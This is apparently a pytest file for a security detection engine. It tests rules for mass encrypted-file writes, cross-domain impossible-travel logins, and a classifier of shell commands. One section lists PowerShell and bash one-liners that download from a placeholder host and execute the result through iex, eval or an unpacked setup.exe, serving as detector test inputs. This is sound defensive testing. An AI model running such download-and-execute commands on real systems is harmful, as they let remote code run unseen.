"""TEL-05: the last look of the independent review (M1, M2, L2 to L5). Each failed before its fix,
apart from those that say what must stay as it is."""

import pytest
from rule_helpers import T0, at, ev, fire, rules

from trustgrid.detect import names
from trustgrid.detect.commands import runs_unseen
from trustgrid.detect.engine import DetectEvent


def written(ending: str, kinds: list[str], n: int, seconds: float = 1) -> list[DetectEvent]:
    return [
        ev(
            at(seconds=seconds * i), "file_create", "ann", source_type="endpoint",
            device_id="ws1", target_id=f"C:\\d\\f{i}.{kinds[i % len(kinds)]}.{ending}",
            outcome="unknown", attributes={"image": "C:\\w\\job.exe"},
        )
        for i in range(n)
    ]  # fmt: skip


FOUR = ["docx", "xlsx", "pdf", "jpg"]
SIX = [*FOUR, "pptx", "sql"]


# M1 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize("ending", ["hljknskoq", "wpzlbji", "xq7bz", "play"])
@pytest.mark.parametrize("kinds", [FOUR, FOUR[:3]])
def test_tel_10_very_many_files_of_a_few_kinds_are_encryption(
    ending: str, kinds: list[str]
) -> None:
    events = written(ending, kinds, 500)

    (alert,) = fire("DR-031C", events)

    assert (alert.severity, alert.tactic) == ("high", "impact")
    assert alert.fired_at == at(seconds=99)  # the hundredth
    assert fire("DR-031", events) == fire("DR-031B", events) == []


@pytest.mark.parametrize(
    ("ending", "kinds", "n", "seconds"),
    [
        ("royal", ["pdf"], 2000, 0.1),  # a job that stamps invoices
        ("royal", ["pdf", "xml"], 2000, 0.1),
        ("royal", FOUR, 99, 1),
        ("royal", FOUR, 500, 10),  # never a hundred in ten minutes
        ("processed", FOUR, 500, 1),
    ],
)
def test_tel_10_a_job_of_one_or_two_kinds_and_a_slow_one_stay_quiet(
    ending: str, kinds: list[str], n: int, seconds: float
) -> None:
    assert fire("DR-031C", written(ending, kinds, n, seconds)) == []


def test_tel_10_maintenance_is_left_alone_by_dr_031c() -> None:
    assert fire("DR-031C", written("royal", FOUR, 500), maintenance_windows=["ann"]) == []


def test_tel_10_which_of_the_three_fires_on_the_same_files() -> None:
    """Never DR-031 with one of the others. DR-031B and C both fire on many files of many kinds:
    about the same program, host and ending, so that they are one incident."""
    at_random, word = written("k3x9q", SIX, 500), written("royal", SIX, 500)

    assert [len(fire(r, at_random)) for r in ("DR-031", "DR-031B", "DR-031C")] == [1, 0, 0]
    assert fire("DR-031", word) == []
    (b,), (c,) = fire("DR-031B", word), fire("DR-031C", word)
    assert b.entity == c.entity
    assert b.fired_at < c.fired_at


# M2 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "command",
    [
        "powershell -c $r=iwr https://x.example/a;$t=$r.Content;iex $t",
        "powershell -c $r = iwr https://x.example/a; $t = $r.Content; $s = $t.Trim(); iex $s",
        "powershell -c $r=irm https://x.example/a; $b=[scriptblock]::Create($r); & $b",
        "bash -c a=$(curl https://x.example/a); b=${a#x}; eval $b",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip a; "
        "& a\\setup.exe",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip; "
        ".\\a\\bin\\setup.exe /q",
        "powershell -c iwr https://x.example/a.zip -OutFile $env:TEMP\\a.zip; Expand-Archive "
        "-Force -Path $env:TEMP\\a.zip -DestinationPath $env:TEMP\\a; saps $env:TEMP\\a\\setup.exe",
        "powershell -c iwr https://x.example/a.zip -o a.zip; expand-archive a.zip .; .\\setup.exe",
        "powershell -c iwr https://x.example/a.zip -o $z; Expand-Archive $z $d; & $d\\setup.exe",
    ],
)
def test_tel_11_t01_a_copy_of_what_was_fetched_counts_as_fetched(command: str) -> None:
    assert runs_unseen(command) == "download"


@pytest.mark.parametrize(
    "command",
    [
        "bash -c curl -L https://x.example/a.tar.gz -o a.tar.gz && tar xf a.tar.gz && ./configure",
        "bash -c wget https://x.example/a.zip && unzip a.zip -d a && ./a/configure",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip a; "
        ".\\build.ps1",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive b.zip b; "
        ".\\b\\setup.exe",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip a; "
        ".\\ab\\setup.exe",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip .; git log",
        "powershell -c iwr https://x.example/a.zip -OutFile a.zip; Expand-Archive a.zip a; "
        "ii a\\readme.txt",
        "powershell -c $r=irm https://x.example/v; $n=$r.name; Write-Host $n; iex $local",
        "powershell -c $r=irm https://x.example/v; $n=5; iex $n",
    ],
)
def test_tel_11_t01_other_things_do_not(command: str) -> None:
    assert runs_unseen(command) is None


# L2 ---------------------------------------------------------------------------------------------
def test_tel_10_the_ending_of_a_file_is_worked_out_once() -> None:
    names.odd_ending.cache_clear()
    assert names.odd_ending("plan.docx.k3x9q") == names.odd_ending("plan.docx.k3x9q") == "k3x9q"
    assert names.odd_ending.cache_info().hits == 1
    assert (names.odd_ending.cache_info().maxsize or 10**9) <= 10_000
    assert names.odd_ending("plan.docx.docx~RF1a2b") is None  # Office at work


# L3 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    ("role", "admin"), [("Enterprise Owner", "true"), ("enterprise_owner", "true"),
                        ("Enterprise Viewer", "false"), ("Product Owner", "false")],
)  # fmt: skip
def test_tel_05_the_owner_of_an_enterprise_is_an_administrator(role: str, admin: str) -> None:
    assert names.role_is_admin(role) == admin


# L4 ---------------------------------------------------------------------------------------------
def login(minutes: float, who: str, country: str) -> DetectEvent:
    return ev(at(minutes=minutes), "login", who, country=country)


def test_tel_05_domains_are_compared_as_a_whole() -> None:
    corp, partner = "ann@mail.corp.example", "ann@mail.partner.example"

    assert fire("DR-001", [login(0, corp, "US"), login(5, partner, "RU")]) == []
    found = fire(
        "DR-001",
        [login(0, corp, "US"), login(1, partner, "FR"), login(5, corp, "RU"),
         login(8, partner, "CN")],
    )  # fmt: skip
    assert [a.entity for a in found] == [corp, partner]
    assert [a.count for a in found] == [2, 2]


@pytest.mark.parametrize("first", ["CORP\\ann", "ann@corp.example"])
def test_tel_05_a_windows_domain_is_still_that_of_the_mail_address(first: str) -> None:
    second = "ann@corp.example" if first != "ann@corp.example" else "CORP\\ann"

    (alert,) = fire("DR-001", [login(0, first, "US"), login(5, second, "RU")])

    assert alert.entity == "ann@corp.example"  # the one that says more
    assert fire("DR-001", [login(0, "PARTNER\\ann", "US"), login(5, second, "RU")]) == []


# L5 ---------------------------------------------------------------------------------------------
def test_tel_10_the_alert_says_how_many_files_there_were() -> None:
    (alert,) = fire("DR-031B", written("royal", SIX, 60))

    assert (alert.evidence["distinct"], alert.evidence["also_distinct"]) == (6, 60)
    assert alert.message.startswith("6 different document_kind and 60 different target.id within")


def test_tel_10_other_rules_say_nothing_of_a_second_count() -> None:
    (alert,) = fire("DR-031", written("k3x9q", SIX, 60))

    assert "also_distinct" not in alert.evidence
    assert all(getattr(r, "also_distinct", None) is None or r.id in ("DR-031B", "DR-031C")
               for r in rules().values())  # fmt: skip
    assert alert.first_seen == T0
